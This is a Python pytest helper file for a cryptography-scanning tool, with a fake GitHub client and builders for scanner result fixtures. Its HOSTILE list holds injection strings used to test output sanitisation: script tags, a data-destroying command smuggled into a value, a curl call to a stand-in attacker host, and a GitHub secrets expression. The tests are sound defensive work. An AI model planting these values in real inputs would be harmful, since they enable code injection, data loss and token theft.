from __future__ import annotations

import json
from pathlib import Path

import pytest

from pqcscan.github import GitHub

FIXTURES = Path(__file__).parent / "fixtures"
SHA = "0123456789abcdef0123456789abcdef01234567"

# Strings a hostile repository or requester might plant. None may survive into rendered output.
HOSTILE = [
    "@attacker",
    "<img src=x onerror=alert(1)>",
    "[click](https://evil.example/x)",
    "https://evil.example/auto",
    "`; rm -rf / #",
    "$(curl evil.example)",
    "${{ secrets.GITHUB_TOKEN }}",
    "</details><script>alert(1)</script>",
    "a|b|c",
    "\u202egnp.exe",
]


class FakeGitHub(GitHub):
    """Answers requests from a route table and records every call."""

    def __init__(self, routes: dict | None = None):
        super().__init__(token="test-token")
        self.routes = routes or {}
        self.calls: list[tuple[str, str, object]] = []

    def request(self, method, path, body=None, params=None):
        self.calls.append((method, path, body))
        key = (method, path)
        if key in self.routes:
            value = self.routes[key]
            value = value(body, params) if callable(value) else value
            return value if isinstance(value, tuple) else (200, value)
        if method in ("POST", "PATCH", "DELETE"):
            return 200, {}
        return 404, {"message": "Not Found"}

    def sent(self, method: str, suffix: str) -> list:
        return [body for m, path, body in self.calls if m == method and path.endswith(suffix)]


@pytest.fixture
def fake_github():
    return FakeGitHub


def write_raw(raw: Path, *, pqc=None, weak=None, cbomkit=None, theia=None, names=(), languages=None, meta=None, statuses=None) -> Path:
    """Create a raw scan directory the way the scan stage would.

    ``names`` is the name search's hits as ``(path, line, name)``; by default it ran and found nothing. Pass a
    string or a dict to write that as the file instead, or None for a scan where it was skipped.
    """
    raw.mkdir(parents=True, exist_ok=True)
    if isinstance(names, (list, tuple)):
        names = {"schema_version": 1, "files_scanned": 1, "truncated": None, "hits": [{"path": p, "line": n, "name": name} for p, n, name in names]}
    files = {
        "bearer-pqc": ("bearer-pqc.json", pqc), "bearer-weak": ("bearer-weak.json", weak), "cbomkit": ("cbomkit.json", cbomkit),
        "theia": ("theia.json", theia), "pq-names": ("pq-names.json", names),
    }  # fmt: skip
    scanners = []
    for name, (filename, content) in files.items():
        status = (statuses or {}).get(name, "ok" if content is not None else "skipped")
        if content is not None:
            (raw / filename).write_text(content if isinstance(content, str) else json.dumps(content))
        scanners.append({"name": name, "status": status, "duration_s": 1.5, "detail": ""})
    (raw / "languages.json").write_text(json.dumps(languages or {"languages": [{"name": "Python", "bytes": 1000, "files": 2}]}))
    base = {"target": {"slug": None, "sha": None, "path": "/src", "name": "src"}, "tools": {"bearer": "2.1.3"}, "scanners": scanners, "started_at": "2026-12-06T00:00:00Z"}
    (raw / "scan-meta.json").write_text(json.dumps({**base, **(meta or {})}))
    return raw


def bearer_finding(rule_id: str, filename: str, line: int, code: str = "", **extra) -> dict:
    return {
        "id": rule_id, "title": "ignored", "description": "ignored", "cwe_ids": ["327"], "filename": filename,
        "full_filename": f"/src/{filename}", "line_number": line, "code_extract": code,
        "source": {"start": line, "end": line, "column": {"start": 5, "end": 40}},
        "fingerprint": "bfed73912fb77f59bb722afd0fa32d5c_0", **extra,
    }  # fmt: skip


def crypto_component(name: str, asset_type: str, props: dict, occurrences=(), ref: str | None = None) -> dict:
    key = {"algorithm": "algorithmProperties", "protocol": "protocolProperties", "certificate": "certificateProperties", "related-crypto-material": "relatedCryptoMaterialProperties"}[asset_type]
    component = {"type": "cryptographic-asset", "name": name, "bom-ref": ref or f"ref-{name}", "cryptoProperties": {"assetType": asset_type, key: props}}
    if occurrences:
        component["evidence"] = {"occurrences": [{"location": loc, **({"line": line} if line else {})} for loc, line in occurrences]}
    return component
